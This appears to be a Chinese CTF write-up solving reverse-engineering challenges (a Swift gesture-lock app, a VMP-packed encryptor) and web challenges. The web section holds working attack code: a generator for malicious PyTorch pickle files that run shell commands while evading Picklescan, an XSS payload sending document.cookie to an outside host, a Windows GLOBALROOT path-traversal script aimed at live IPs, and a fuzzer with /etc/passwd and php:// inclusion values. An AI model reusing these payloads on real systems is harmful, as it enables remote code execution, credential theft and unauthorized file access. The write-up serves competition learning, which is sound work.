这是一个标准的 iOS App Bundle 结构， Nine 是 Mach-O 格式的可执行文件。

2. 初步分析

使用 IDA Pro 打开 Nine 文件，通过字符串发现关键信息：

```none
"Right! flag is :" @ 0x100007394
"Wrong..LetGoAndMovOn!"
"Please draw an unlock pattern"
```

从类名和函数名可以看出这是一个 Swift 编写的手势解锁应用 ：

GestureLockView - 手势锁视图

LockNodeView - 锁节点视图

LockLinesView - 连线视图

LockViewModel - 核心逻辑

3. 核心数据结构

通过分析 sub_100006258 （LockViewModel 初始化函数），找到三个关键数据：

Weight 数组 (0x100010320)

权重数组，用于计算解锁路径的 key 值：

```python
weights 
=
 
[
10564859903
,
 
880404991
,
 
67723460
,
 
4837390
,
 
322492
,
 
20155
,
 
1185
,
 
65
,
 
3
]
```

Target 数组 (0x100010390)

33个目标 key 值，对应 flag 的每个字符：

```python
targets 
=
 
[

 
14599243207
,
 
60002986363
,
 
14560544087
,
 
22317571743
,
 
68376508563
,

 
25193127450
,
 
12705425144
,
 
26108707849
,
 
33544207307
,
 
81606770389
,

 
22317571743
,
 
77570576608
,
 
86640094905
,
 
81606770389
,
 
14560544087
,

 
12705425144
,
 
14560544087
,
 
22317571743
,
 
68376508563
,
 
81606770389
,

 
14587757950
,
 
12705425144
,
 
48799590969
,
 
24155668525
,
 
81606770389
,

 
22505151037
,
 
26108707849
,
 
48760891849
,
 
81606770389
,
 
14248371181
,

 
60362888175
,
 
48995988997
,
 
15440949078

]
```

Map List (0x1000104C0)

路径到字符的映射表（39个条目）：

| 路径 |

| 字符 |

| 路径 |

| 字符 |

| 1478 |

| L |

| 582 |

| i |

| 147 |

| l |

| 2147859 |

| a |

| 6589 |

| c |

| 248 |

| { |

| 125879 |

| 1 |

| 2587413 |

| 0 |

| 321456987 |

| S |

| 789 |

| _ |

| 7415963 |

| N |

| 825479 |

| d |

| 1475963 |

| w |

| 4758 |

| n |

| 23598 |

| 3 |

| 21745 |

| f |

| 475 |

| r |

| 14257 |

| y |

| 58746 |

| o |

| 47869 |

| u |

| 157 |

| } |

| … |

| … |

4. 算法分析

九宫格布局：

```none
┌───┬───┬───┐
│ 1 │ 2 │ 3 │
├───┼───┼───┤
│ 4 │ 5 │ 6 │
├───┼───┼───┤
│ 7 │ 8 │ 9 │
└───┴───┴───┘
```

从 sub_1000069A4 分析出 key 的计算公式：

```python
def
 
calc_key
(
path
)
:

 key 
=
 
0

 
for
 i
,
 node_char 
in
 
enumerate
(
path
)
:

 node 
=
 
int
(
node_char
)
 
# '1'-'9' 直接作为数字

 key 
+=
 weights
[
i
]
 
*
 node
 
return
 key
```

验证流程 ：

用户绘制解锁路径，生成路径字符串（如 “147”）

根据路径计算 key 值

在 map_list 中查找对应字符

将所有字符拼接成 flag

5. 解密脚本

```python
weights 
=
 
[
10564859903
,
 
880404991
,
 
67723460
,
 
4837390
,
 
322492
,
 
20155
,
 
1185
,
 
65
,
 
3
]

targets 
=
 
[

 
14599243207
,
 
60002986363
,
 
14560544087
,
 
22317571743
,
 
68376508563
,

 
25193127450
,
 
12705425144
,
 
26108707849
,
 
33544207307
,
 
81606770389
,

 
22317571743
,
 
77570576608
,
 
86640094905
,
 
81606770389
,
 
14560544087
,

 
12705425144
,
 
14560544087
,
 
22317571743
,
 
68376508563
,
 
81606770389
,

 
14587757950
,
 
12705425144
,
 
48799590969
,
 
24155668525
,
 
81606770389
,

 
22505151037
,
 
26108707849
,
 
48760891849
,
 
81606770389
,
 
14248371181
,

 
60362888175
,
 
48995988997
,
 
15440949078

]

map_list 
=
 
{

 
'1478'
:
 
'L'
,
 
'582'
:
 
'i'
,
 
'147'
:
 
'l'
,
 
'2147859'
:
 
'a'
,
 
'6589'
:
 
'c'
,

 
'248'
:
 
'{'
,
 
'125879'
:
 
'1'
,
 
'2587413'
:
 
'0'
,
 
'321456987'
:
 
'S'
,
 
'789'
:
 
'_'
,

 
'7415963'
:
 
'N'
,
 
'825479'
:
 
'd'
,
 
'1475963'
:
 
'w'
,
 
'4758'
:
 
'n'
,

 
'23598'
:
 
'3'
,
 
'21745'
:
 
'f'
,
 
'475'
:
 
'r'
,
 
'14257'
:
 
'y'
,

 
'58746'
:
 
'o'
,
 
'47869'
:
 
'u'
,
 
'157'
:
 
'}'
,
 
'125478'
:
 
'2'
,

 
'14528'
:
 
'4'
,
 
'214587'
:
 
'5'
,
 
'458712'
:
 
'6'
,
 
'1238'
:
 
'7'
,

 
'893256'
:
 
'9'
,
 
'74269'
:
 
'G'
,
 
'32478965'
:
 
'V'
,
 
'183'
:
 
'T'
,

 
'13258'
:
 
'P'
,
 
'45217'
:
 
'M'
,
 
'7418369'
:
 
'W'
,
 
'1472963'
:
 
'Q'
,

 
'42689'
:
 
'H'
,
 
'1745639'
:
 
'K'
,
 
'24718'
:
 
'A'
,

}

def
 
calc_key
(
path
)
:

 key 
=
 
0

 
for
 i
,
 c 
in
 
enumerate
(
path
)
:

 
if
 i 
>=
 
len
(
weights
)
:

 
break

 key 
+=
 weights
[
i
]
 
*
 
int
(
c
)

 
return
 key

# 建立 key -> char 映射

key_to_char 
=
 
{
calc_key
(
path
)
:
 char 
for
 path
,
 char 
in
 map_list
.
items
(
)
}

# 解码 flag

flag 
=
 
''
.
join
(
key_to_char
.
get
(
t
,
 
'?'
)
 
for
 t 
in
 targets
)

print
(
f"Flag: 
{
flag
}
"
)
```

6. 结果

```none
Flag: Lilac{10S_aNd_l1lac_w1n3_f0r_you}
```

### Kilogram

程序加了VMP壳，通过测试程序就是读取flag文件中的内容加密后写入到flag.enc中

再start下断点后再去打开字符串窗口可以发现 flag ./flag.enc这些字符串都加载到内存中了

程序定然会使用这些字符串，我们只需打硬件断点在这几个字符串上一直跟到关键逻辑即可

定位到关键逻辑我们开始分析，首先通过一个貌似是HMAC算法生成了两个64字节的随机数数组

然后根据第一个生成的数组来打乱SBOX后和输入进行XOR

然后根据第二个生成的数组来打乱SBOX和第一个生成的数组去XOR

最后就是写入一个魔术头以及被加密后的第一个生成的数组，以及生成第二个数组所需要的参数，密文，和最后16个不知道什么的字节不过不重要

编写脚本Patch将生成第二个的随机数参数换成flag.enc中提供的参数，这样就可以得到第二次生成的随机数

```python
data 
=
 
open
(
r"flag.enc"
,
"rb"
)
.
read
(
)

print
(
data
[
8
+
64
:
8
+
64
+
32
]
)
```

```python
from
 idaapi 
import
 
*

addr 
=
 
0xE618C0

data 
=
 
b':\xb8t\xd6\x17\xf7\x81N\xab\xdfT\x1c\x1c\x02og\xa8 OzwS\x9f\x9d^\xb6\xb2\xd2N\xc8\xe3\xda'

for
 i 
in
 
range
(
32
)
:

 patch_byte
(
addr
+
i
,
data
[
i
]
)
```

拿到第二次的随机数从而解密出第一次的随机数最后解密出flag

```python
from
 typing 
import
 Sequence
,
 Union

def
 
ksa_like
(
v135
:
 Union
[
bytes
,
 
bytearray
,
 Sequence
[
int
]
]
)
 
-
>
 
bytearray
:

 
 
if
 
len
(
v135
)
 
<
 
0x40
:

 
raise
 ValueError
(
"v135 length must be >= 0x40 (64 bytes)"
)

 S 
=
 
bytearray
(
256
)

 
for
 i 
in
 
range
(
256
)
:

 S
[
i
]
 
=
 
(
i 
+
 
4
)
 
&
 
0xFF
 

 v164 
=
 
0

 
for
 j 
in
 
range
(
256
)
:

 v31 
=
 S
[
j
]
 
 v11 
=
 v31 
+
 v164 
 key_byte 
=
 v135
[
j 
%
 
0x40
]
 

 v164 
=
 
(
v11 
+
 key_byte
)
 
&
 
0xFF
 

 S
[
j
]
,
 S
[
v164
]
 
=
 S
[
v164
]
,
 S
[
j
]

 
return
 S

if
 __name__ 
==
 
"__main__"
:

 file_data
=
 
open
(
r"flag.enc"
,
"rb"
)
.
read
(
)

 enc 
=
 
bytearray
(
file_data
[
8
:
8
 
+
 
64
]
)

 sbox
=
[
0xFB
,
 
0xA8
,
 
0xC6
,
 
0xC7
,
 
0x16
,
 
0x58
,
 
0x64
,
 
0xE5
,
 
0xB5
,
 
0x6F
,

 
0xD4
,
 
0x2B
,
 
0xD6
,
 
0x15
,
 
0x8B
,
 
0x2E
,
 
0x99
,
 
0x23
,
 
0x67
,
 
0xB8
,

 
0xEA
,
 
0x03
,
 
0xD9
,
 
0x63
,
 
0xE0
,
 
0x97
,
 
0x17
,
 
0x6A
,
 
0xE8
,
 
0x65
,

 
0xF4
,
 
0x03
,
 
0x8F
,
 
0xE1
,
 
0x94
,
 
0xD6
,
 
0x8F
,
 
0x61
,
 
0x3D
,
 
0x38
,

 
0xB1
,
 
0x72
,
 
0xC1
,
 
0x06
,
 
0xF3
,
 
0x82
,
 
0x63
,
 
0x51
,
 
0xE1
,
 
0x7E
,

 
0x97
,
 
0x7D
,
 
0x52
,
 
0xB1
,
 
0xBD
,
 
0xDD
,
 
0x73
,
 
0xE5
,
 
0xDB
,
 
0x3C
,

 
0x38
,
 
0x22
,
 
0x78
,
 
0x15
]

 res 
=
 ksa_like
(
sbox
)

 
for
 i 
in
 
range
(
len
(
enc
)
)
:

 enc
[
i
]
 
^
=
 res
[
i
]

 res1 
=
 ksa_like
(
enc
)

 enc_1 
=
 
bytearray
(
file_data
[
8
+
64
+
32
:
-
16
]
)

 
for
 i 
in
 
range
(
len
(
enc_1
)
)
:

 enc_1
[
i
]
 
^
=
 res1
[
i 
&
 
0xff
]

 
open
(
"1.jpg"
,
"wb"
)
.
write
(
enc_1
)
```

## WEB

### Nailong

环境

http://1.95.143.126:8501/ 每10分钟刷新一次

结论

先说说从文字可得到的信息：Picklescan、固定后缀、 weights_only=False

前置的一些探测准备：框架为streamlit高版本无漏洞、Picklescan会返回Innocuous、 suspicious、dangerous，分别对应白名单匹配、无名单匹配、黑名单匹配，所以根据这个特性结合github上的发版记录可以确认版本 0.0.34（当然也因为这个走了弯路，一直在想这会不会是一个已知CVE，其实应该算一个0day）

核心绕过点是 ZIP 解析差异：

Picklescan 使用 Python zipfile，同名条目读取最后一个。

PyTorch 使用 torch._C.PyTorchFileReader（miniz），同名条目读取第一个。

因此可以构造两个同名 data.pkl：

第一个：恶意 pickle（PyTorch 读取并执行）

最后一个：良性 pickle（Picklescan 读取并判定 innocuous）

攻击链

构造最小化 PyTorch ZIP 包结构，包含必需 metadata 文件。

写入第一个 data.pkl 为恶意 pickle：执行 cat /flag 并抛异常。

写入第二个 data.pkl 为良性 pickle：OrderedDict()，确保 picklescan 只看到 innocuous。

服务器 picklescan 通过；随后 torch.load 读取第一个 data.pkl，异常信息直接回显 flag。

关键行为验证

```python
import
 io
,
 zipfile
,
 torch

buf 
=
 io
.
BytesIO
(
)

with
 zipfile
.
ZipFile
(
buf
,
 
"w"
,
 compression
=
zipfile
.
ZIP_STORED
)
 
as
 zf
:

 zf
.
writestr
(
"archive/data.pkl"
,
 
b"FIRST"
)

 zf
.
writestr
(
"archive/data.pkl"
,
 
b"LAST"
)

buf
.
seek
(
0
)

print
(
zipfile
.
ZipFile
(
buf
)
.
read
(
"archive/data.pkl"
)
)
 
# b"LAST"

buf
.
seek
(
0
)

reader 
=
 torch
.
_C
.
PyTorchFileReader
(
buf
)

print
(
reader
.
get_record
(
"data.pkl"
)
)
 
# b"FIRST"
```

关键脚本

upload_test.py 自己写的streamlit框架上传的脚本，方便调试用

```python
#!/usr/bin/env python3

"""
Streamlit 文件上传测试工具
用于向目标 Streamlit 应用上传 PyTorch 模型文件
"""

from
 streamlit
.
proto 
import
 BackMsg_pb2
,
 ForwardMsg_pb2

import
 websocket

import
 requests

import
 re

import
 uuid

import
 sys

BASE_URL 
=
 
"http://1.95.143.126:8501"

WS_URL 
=
 
"ws://1.95.143.126:8501/_stcore/stream"

def
 
upload_and_test
(
filename
,
 description
=
"Test"
)
:

 
"""上传文件并返回服务器响应"""

 
print
(
f"\n
{
'='
 
*
 
60
}
"
)

 
print
(
f"Testing: 
{
description
}
"
)

 
print
(
f"File: 
{
filename
}
"
)

 
print
(
f"
{
'='
 
*
 
60
}
"
)

 
# 获取 XSRF token

 http_session 
=
 requests
.
Session
(
)

 http_session
.
get
(
f"
{
BASE_URL
}
/_stcore/health"
)

 xsrf_token 
=
 http_session
.
cookies
.
get
(
"_streamlit_xsrf"
)

 
# 连接 WebSocket

 ws 
=
 websocket
.
create_connection
(
WS_URL
,
 timeout
=
15
)

 
# 发送初始化消息

 init_msg 
=
 BackMsg_pb2
.
BackMsg
(
)

 init_msg
.
rerun_script
.
query_string 
=
 
""

 ws
.
send
(
init_msg
.
SerializeToString
(
)
,
 opcode
=
websocket
.
ABNF
.
OPCODE_BINARY
)

 session_id 
=
 
None

 file_uploader_id 
=
 
None

 
# 接收初始消息，获取 session_id 和 widget_id

 
for
 i 
in
 
range
(
20
)
:

 
try
:

 ws
.
settimeout
(
2
)

 result 
=
 ws
.
recv
(
)

 
if
 
isinstance
(
result
,
 
bytes
)
:

 fwd_msg 
=
 ForwardMsg_pb2
.
ForwardMsg
(
)

 fwd_msg
.
ParseFromString
(
result
)

 which 
=
 fwd_msg
.
WhichOneof
(
"type"
)

 
if
 which 
==
 
"new_session"
:

 session_id 
=
 fwd_msg
.
new_session
.
initialize
.
session_id
 
elif
 which 
==
 
"delta"
:

 delta_str 
=
 
str
(
fwd_msg
.
delta
)

 
if
 
"file_uploader"
 
in
 delta_str 
and
 
"Upload PyTorch"
 
in
 delta_str
:

 
match
 
=
 re
.
search
(
r'id: "([^"]+)"'
,
 delta_str
)

 
if
 
match
:

 file_uploader_id 
=
 
match
.
group
(
1
)

 
except
:

 
break

 
print
(
f"Session ID: 
{
session_id
}
"
)

 
print
(
f"Widget ID: 
{
file_uploader_id
}
"
)

 
# 读取文件

 
with
 
open
(
filename
,
 
"rb"
)
 
as
 f
:

 file_content 
=
 f
.
read
(
)

 
# 生成 file_id

 file_id 
=
 
str
(
uuid
.
uuid4
(
)
)

 
# 上传文件 (使用 PUT 方法)

 upload_url 
=
 
f"
{
BASE_URL
}
/_stcore/upload_file/
{
session_id
}
/
{
file_id
}
"

 files 
=
 
{

 
"file"
:
 
(
filename
.
split
(
"/"
)
[
-
1
]
,
 file_content
,
 
"application/octet-stream"
)

 
}

 headers 
=
 
{
"Origin"
:
 
"http://localhost:8501"
,
 
"X-Xsrftoken"
:
 xsrf_token
}

 r 
=
 http_session
.
put
(
upload_url
,
 files
=
files
,
 headers
=
headers
,
 timeout
=
10
)

 
print
(
f"Upload status: 
{
r
.
status_code
}
"
)

 responses 
=
 
[
]

 
if
 r
.
status_code 
==
 
204
:

 
# 发送 widget state 更新，通知 Streamlit 处理上传的文件

 widget_msg 
=
 BackMsg_pb2
.
BackMsg
(
)

 widget_state 
=
 widget_msg
.
rerun_script
.
widget_states
.
widgets
.
add
(
)

 widget_state
.
id
 
=
 file_uploader_id
 file_info 
=
 widget_state
.
file_uploader_state_value
.
uploaded_file_info
.
add
(
)

 file_info
.
file_id 
=
 file_id
 file_info
.
name 
=
 filename
.
split
(
"/"
)
[
-
1
]

 file_info
.
size 
=
 
len
(
file_content
)

 ws
.
send
(
widget_msg
.
SerializeToString
(
)
,
 opcode
=
websocket
.
ABNF
.
OPCODE_BINARY
)

 
# 接收服务器响应

 
for
 i 
in
 
range
(
30
)
:

 
try
:

 ws
.
settimeout
(
2
)

 result 
=
 ws
.
recv
(
)

 
if
 
isinstance
(
result
,
 
bytes
)
:

 fwd_msg 
=
 ForwardMsg_pb2
.
ForwardMsg
(
)

 fwd_msg
.
ParseFromString
(
result
)

 msg_str 
=
 
str
(
fwd_msg
)

 
# 提取 alert 消息

 
if
 
"alert"
 
in
 msg_str
:

 body_match 
=
 re
.
search
(
r'body: "([^"]*)"'
,
 msg_str
)

 format_match 
=
 re
.
search
(
r"format: (\w+)"
,
 msg_str
)

 
if
 body_match
:

 fmt 
=
 format_match
.
group
(
1
)
 
if
 format_match 
else
 
"INFO"

 body 
=
 body_match
.
group
(
1
)

 responses
.
append
(
(
fmt
,
 body
)
)

 
print
(
f"[
{
fmt
}
] 
{
body
}
"
)

 
# 检查是否包含 flag

 
if
 
"flag"
 
in
 body
.
lower
(
)
 
or
 
"hgame"
 
in
 body
.
lower
(
)
:

 
print
(
f"\n!!! POSSIBLE FLAG: 
{
body
}
"
)

 
except
:

 
break

 ws
.
close
(
)

 
return
 responses

def
 
main
(
)
:

 
if
 
len
(
sys
.
argv
)
 
<
 
2
:

 
print
(
f"Usage: 
{
sys
.
argv
[
0
]
}
 <filename> [description]"
)

 sys
.
exit
(
1
)

 filename 
=
 sys
.
argv
[
1
]

 description 
=
 sys
.
argv
[
2
]
 
if
 
len
(
sys
.
argv
)
 
>
 
2
 
else
 
"Test"

 upload_and_test
(
filename
,
 description
)

if
 __name__ 
==
 
"__main__"
:

 main
(
)
```

make_pth.py

```python
#!/usr/bin/env python3

"""
Nailong Detector 2.0 Bypass - Duplicate data.pkl Payload Generator

利用 ZIP 解析差异：
- Picklescan (Python zipfile) 读取同名条目的最后一个
- PyTorch (miniz) 读取同名条目的第一个

构造两个 data.pkl：恶意在前，良性在后。
"""

import
 argparse

import
 pickle

import
 zipfile

from
 collections 
import
 OrderedDict

def
 
build_payload
(
out_path
:
 
str
,
 prefix
:
 
str
,
 cmd
:
 
str
)
 
-
>
 
None
:

 
# 良性 pickle：空 OrderedDict，picklescan 判定 innocuous

 benign_data 
=
 pickle
.
dumps
(
OrderedDict
(
)
,
 protocol
=
4
)

 
# 恶意 pickle：执行命令并抛异常，将结果回显到错误信息

 expr 
=
 
(

 
f"__import__('builtins').exec("

 
f"\"raise Exception(__import__('os').popen('
{
cmd
}
').read().strip())\""

 
f")"

 
)

 
class
 
Evil
:

 
def
 
__reduce__
(
self
)
:

 
return
 
(
eval
,
 
(
expr
,
)
)

 malicious_data 
=
 pickle
.
dumps
(
Evil
(
)
,
 protocol
=
4
)

 
# PyTorch ZIP 最小化必需 metadata

 files 
=
 
{

 
f"
{
prefix
}
/.format_version"
:
 
b"1"
,

 
f"
{
prefix
}
/.storage_alignment"
:
 
b"64"
,

 
f"
{
prefix
}
/byteorder"
:
 
b"little"
,

 
f"
{
prefix
}
/version"
:
 
b"3\n"
,

 
f"
{
prefix
}
/.data/serialization_id"
:
 
b"000"
,

 
}

 
with
 zipfile
.
ZipFile
(
out_path
,
 
"w"
,
 compression
=
zipfile
.
ZIP_STORED
)
 
as
 zf
:

 
# 先写恶意 data.pkl（PyTorch 读取第一个）

 zf
.
writestr
(
f"
{
prefix
}
/data.pkl"
,
 malicious_data
)

 
# 写 metadata

 
for
 name
,
 data 
in
 files
.
items
(
)
:

 zf
.
writestr
(
name
,
 data
)

 
# 最后写良性 data.pkl（Picklescan 读取最后一个）

 zf
.
writestr
(
f"
{
prefix
}
/data.pkl"
,
 benign_data
)

 
print
(
f"[+] Wrote payload: 
{
out_path
}
"
)

 
print
(
f"[+] Command: 
{
cmd
}
"
)

 
print
(
f"[+] Prefix: 
{
prefix
}
"
)

def
 
main
(
)
 
-
>
 
None
:

 parser 
=
 argparse
.
ArgumentParser
(

 description
=
"Create duplicate data.pkl pickle bypass payload"

 
)

 parser
.
add_argument
(

 
"-o"
,
 
"--output"
,

 default
=
"dup_flag_raise.pth"
,

 
help
=
"Output .pth path"

 
)

 parser
.
add_argument
(

 
"--prefix"
,

 default
=
"payload"
,

 
help
=
"Zip archive root prefix"

 
)

 parser
.
add_argument
(

 
"--cmd"
,

 default
=
"cat /flag"
,

 
help
=
"Command to execute (output will be in exception message)"

 
)

 args 
=
 parser
.
parse_args
(
)

 build_payload
(
args
.
output
,
 args
.
prefix
,
 args
.
cmd
)

if
 __name__ 
==
 
"__main__"
:

 main
(
)
```

执行步骤

生成 payload： python3 make_pth.py -o dup_flag_raise.pth

生成 payload：

```bash
python3 make_pth.py 
-o
 dup_flag_raise.pth
```

上传： python3 upload_test.py dup_flag_raise.pth "dup data.pkl bypass"

上传：

```bash
python3 upload_test.py dup_flag_raise.pth 
"dup data.pkl bypass"
```

服务器返回错误中包含 flag。

服务器返回错误中包含 flag。

### Playground

这题目的源码在前端能直接获取，完整扒下来发现index.js有几万行

人肯定是不能看完了，让ai看完，ai发现了一个可疑点

但是这个payload会报错

明显是括号多了，然后根据报错一直让ai改最后是拼接

payload如下

```javascript
evil 
=
 
compile
(

 
"1/0"
,

 
"'+(fetch(\"http://x.x.x.x:x/?c=\"+encodeURIComponent(document.cookie)),'')+'"
,

 
"exec"

)

exec
(
evil
)
```

### Path

参考文章

https://projectzero.google/2016/02/the-definitive-guide-on-win32-to-nt.html

Windows路径转换中存在符号链接 \\?\GLOBALROOT ，它允许直接访问对象管理器中的任何内容

先使用 http://1.95.51.2:8080/api/diag/read?path=%5C%5C%3F%5CC:%5Ctoken%5Caccess_key.txt

先获取token

再使用 \\?\GLOBALROOT\??\UNC\172.20.0.10\backup\flag.txt 绕过UNC限制

这个payload会被识别为本地设备路径，通过验证在NT层级，GLOBALROOT解析后最终指向正确的SMB重定向器设备

```python
import
 requests

import
 urllib
.
parse

resp 
=
 requests
.
get
(
'http://1.95.51.2:8080/api/diag/read?path=%5C%5C%3F%5CC:%5Ctoken%5Caccess_key.txt'
,
 timeout
=
10
)

token 
=
 resp
.
json
(
)
[
'token'
]

print
(
f"Token: 
{
token
}
\n"
)

paths 
=
 
[

 
r'\\?\GLOBALROOT\??\UNC\172.20.0.10\backup\flag.txt'
,

 
r'\\?\GLOBALROOT\DosDevices\UNC\172.20.0.10\backup\flag.txt'
,

 

 
r'\\?\GLOBALROOT\Device\LanmanRedirector\172.20.0.10\backup\flag.txt'
,

 

 
r'\\?\GLOBALROOT\Device\WebDavRedirector\172.20.0.10\backup\flag.txt'
,

 

 
r'\\?\GLOBALROOT\Device\Mup\172.20.0.10\backup\flag.txt'
,

 

 
r'\\?\GlobalRoot\Device\LanmanRedirector\172.20.0.10\backup\flag.txt'
,

]

for
 path 
in
 paths
:

 path_enc 
=
 urllib
.
parse
.
quote
(
path
)

 url 
=
 
f'http://1.95.51.2:8080/api/export/read?path=
{
path_enc
}
&token=
{
token
}
'

 

 display_path 
=
 path
[
20
:
]
 
if
 
len
(
path
)
 
>
 
20
 
else
 path
 
 
try
:

 resp 
=
 requests
.
get
(
url
,
 timeout
=
5
)

 data 
=
 resp
.
json
(
)

 
 
if
 data
.
get
(
'success'
)
:

 
print
(
f"[!!!SUCCESS!!!] 
{
path
}
"
)

 
print
(
f"Response: 
{
data
}
"
)

 
print
(
)

 exit
(
0
)

 
else
:

 error 
=
 data
.
get
(
'error'
,
 
''
)

 
if
 
'File not found'
 
in
 error
:

 
print
(
f"[!] 
{
display_path
}
 -> File not found (path validated!)"
)

 
elif
 
'UNC'
 
in
 error
:

 
print
(
f"[X] 
{
display_path
}
 -> UNC blocked"
)

 
elif
 
'Invalid'
 
in
 error
:

 
print
(
f"[-] 
{
display_path
}
 -> Token/Path invalid"
)

 
else
:

 
print
(
f"[-] 
{
display_path
}
 -> 
{
error
[
:
40]
}
"
)

 
except
 Exception 
as
 e
:

 
print
(
f"[E] 
{
display_path
}
 -> 
{
str
(
e
)
[
:
40]
}
"
)

print
(
"\n[*] Testing alternative UNC bypass patterns from the article..."
)

alt_paths 
=
 
[

 
r'\\?\;LanmanRedirector\172.20.0.10\backup\flag.txt'
,

 
r'\\;\LanmanRedirector\172.20.0.10\backup\flag.txt'
,

 
 
 
r'\\?\UNC\172.20.0.10\..\backup\flag.txt'
,

]

for
 path 
in
 alt_paths
:

 path_enc 
=
 urllib
.
parse
.
quote
(
path
)

 url 
=
 
f'http://1.95.51.2:8080/api/export/read?path=
{
path_enc
}
&token=
{
token
}
'

 
 
try
:

 resp 
=
 requests
.
get
(
url
,
 timeout
=
5
)

 data 
=
 resp
.
json
(
)

 
 
if
 data
.
get
(
'success'
)
:

 
print
(
f"[!!!SUCCESS!!!] 
{
path
}
"
)

 
print
(
f"Response: 
{
data
}
"
)

 exit
(
0
)

 
else
:

 
print
(
f"[-] 
{
path
}
: 
{
data
.
get
(
'error'
,
 
''
)
[
:
30]
}
"
)

 
except
:

 
pass
```

### keep

扫描目录发现全是404，访问不存在的文件回显index.php,显然是php -s起的服务，找到源码泄露漏洞，php版本匹配： PHP Development Server <= 7.4.21 - Remote Source Disclosure — ProjectDiscovery Blog

要注意关闭update content-length

但是直接连这个马是404，尝试让bak文件以php解析

上面下面都试过传参，结果是下面传参

### CheckIn

进去是一个代码执行页面

扫到/backup.zip

代码分析

```python
#Python 3.14.2

import
 re

from
 collections 
import
 UserList

from
 sys 
import
 argv

class
 
LockedList
(
UserList
)
:

 
def
 
__setitem__
(
self
,
 key
,
 value
)
:

 
raise
 Exception
(
"Assignment blocked!"
)

def
 
sandbox
(
)
:

 
if
 
len
(
argv
)
 
!=
 
2
:

 
print
(
"ERROR: Missing code"
)

 
return

 
try
:

 status 
=
 LockedList
(
[
False
]
)

 status_id 
=
 
id
(
status
)

 user_input 
=
 argv
[
1
]
.
encode
(
'idna'
)
.
decode
(
'ascii'
)
.
rstrip
(
'-'
)

 
if
 re
.
search
(
r'[0-9A-Z]'
,
 user_input
)
:

 
print
(
"FORBIDDEN: No numbers or alphas"
)

 
return

 
if
 re
.
search
(
r'[_\s=+\[\],"\'\<\>\-\*@#$%^&\\\|\{\}\:;]'
,
 user_input
)
:

 
print
(
"FORBIDDEN: Incorrect symbol detected"
)

 
return

 
if
 re
.
search
(
r'(status|flag|update|setattr|getattr|eval|exec|import|locals|os|sys|builtins|open|or|and|not|is|breakpoint|exit|print|quit|help|input|globals)'
,
 user_input
.
casefold
(
)
)
:

 
print
(
"FORBIDDEN: Keywords detected"
)

 
return

 
if
 
len
(
user_input
)
 
>
 
60
:

 
print
(
"FORBIDDEN: Input too long! Keep it concise and it is very simple."
)

 
return

 
eval
(
user_input
)

 
 
if
 status
[
0
]
 
and
 
id
(
status
)
 
==
 status_id
:

 
with
 
open
(
'/flag'
,
 
'r'
)
 
as
 f
:

 flag 
=
 f
.
read
(
)
.
strip
(
)

 
print
(
f"SUCCESS! Flag: 
{
flag
}
"
)

 
else
:

 
print
(
f"FAILURE: status is still 
{
status
}
"
)

 
 
except
 Exception 
as
 e
:

 
print
(
f"Don't be evil~ And I won't show you this error :)"
)

if
 __name__ 
==
 
'__main__'
:

 sandbox
(
)
```

主要是三段限制：

user_input = argv[1].encode('idna').decode('ascii').rstrip('-') ：最终进入过滤/eval 的一定是 ASCII 字符串。

user_input = argv[1].encode('idna').decode('ascii').rstrip('-') ：最终进入过滤/eval 的一定是 ASCII 字符串。

三段正则过滤： [0-9A-Z] 禁止数字和大写字母。 [_\s=+\[\],"'\<\>\-\*@#$%^&\\\|\{\}\:;] 禁止下划线、空白、等号、方括号、引号、逗号等大量符号。 关键词黑名单： status/flag/update/setattr/getattr/eval/exec/import/...

三段正则过滤：

[0-9A-Z] 禁止数字和大写字母。

[0-9A-Z] 禁止数字和大写字母。

[_\s=+\[\],"'\<\>\-\*@#$%^&\\\|\{\}\:;] 禁止下划线、空白、等号、方括号、引号、逗号等大量符号。

[_\s=+\[\],"'\<\>\-\*@#$%^&\\\|\{\}\:;] 禁止下划线、空白、等号、方括号、引号、逗号等大量符号。

关键词黑名单： status/flag/update/setattr/getattr/eval/exec/import/...

关键词黑名单：

```none
status/flag/update/setattr/getattr/eval/exec/import/...
```

长度限制：<= 60。

长度限制：<= 60。

可以很清晰的看到拿到flag的要求：

```python
if
 status
[
0
]
 
and
 
id
(
status
)
 
==
 status_id
:

 
with
 
open
(
'/flag'
,
 
'r'
)
 
as
 f
:

 flag 
=
 f
.
read
(
)
.
strip
(
)

 
print
(
f"SUCCESS! Flag: 
{
flag
}
"
)

else
:

 
print
(
f"FAILURE: status is still 
{
status
}
"
)
```

status[0] 为真值

id(status) 不变

黑名单禁了 status、locals、globals，但没有禁 dir/vars/min/get/append/pop。

原地改状态且不触发 __setitem__

status 是 LockedList(UserList)，封了 __setitem__ ，但 UserList 的 append/pop 仍可用 。

最终payload：

```javascript
vars
(
)
.
get
(
min
(
dir
(
)
)
)
.
append
(
~
vars
(
)
.
get
(
min
(
dir
(
)
)
)
.
pop
(
)
)
```

长度刚好 60

脚本

```python
import
 requests

import
 itertools

import
 random

import
 time

from
 collections 
import
 Counter

from
 concurrent
.
futures 
import
 ThreadPoolExecutor

BASE 
=
 
"http://61.147.171.105:53531"

UA 
=
 
"Mozilla/5.0"

TIMEOUT 
=
 
5

MAX_WORKERS 
=
 
10

RETRIES 
=
 
2

SLEEP_RANGE 
=
 
(
0.02
,
 
0.08
)

RETRY_CODES 
=
 
{
502
,
 
503
,
 
504
}

SESSION 
=
 requests
.
Session
(
)

# Common parameter names

param_names 
=
 
[

 
"a"
,
"b"
,
"c"
,
"s"
,
"p"
,
"id"
,
"page"
,
"file"
,
"path"
,
"include"
,
"inc"
,
"dir"
,

 
"debug"
,
"source"
,
"show"
,
"view"
,
"cmd"
,
"exec"
,
"shell"
,
"token"
,
"key"

]

# Common parameter values

param_values 
=
 
[

 
"1"
,
"test"
,
"index.php"
,
"/etc/passwd"
,
"phpinfo()"
,

 
"php://filter/convert.base64-encode/resource=index.php"
,

 
"php://input"
,
"data://text/plain,<?php phpinfo();?>"
,

]

# Common path variants

paths 
=
 
[

 
""
,
 
"index.php"
,
 
"index.php/"
,
 
"index.PHP"
,
 
"index.php/."
,

 
"index.php.."
,
 
"index.php%00"
,
 
"index.php?"
,
 
"./index.php"
,

]

# Common methods

methods 
=
 
[
"GET"
,
"POST"
,
"HEAD"
,
"OPTIONS"
]

def
 
build_url
(
path
)
:

 
if
 
not
 path
:

 
return
 BASE 
+
 
"/"

 
if
 
not
 path
.
startswith
(
"/"
)
:

 path 
=
 
"/"
 
+
 path
 
return
 BASE 
+
 path

def
 
req
(
path
,
 method
=
"GET"
,
 params
=
None
,
 data
=
None
,
 headers
=
None
)
:

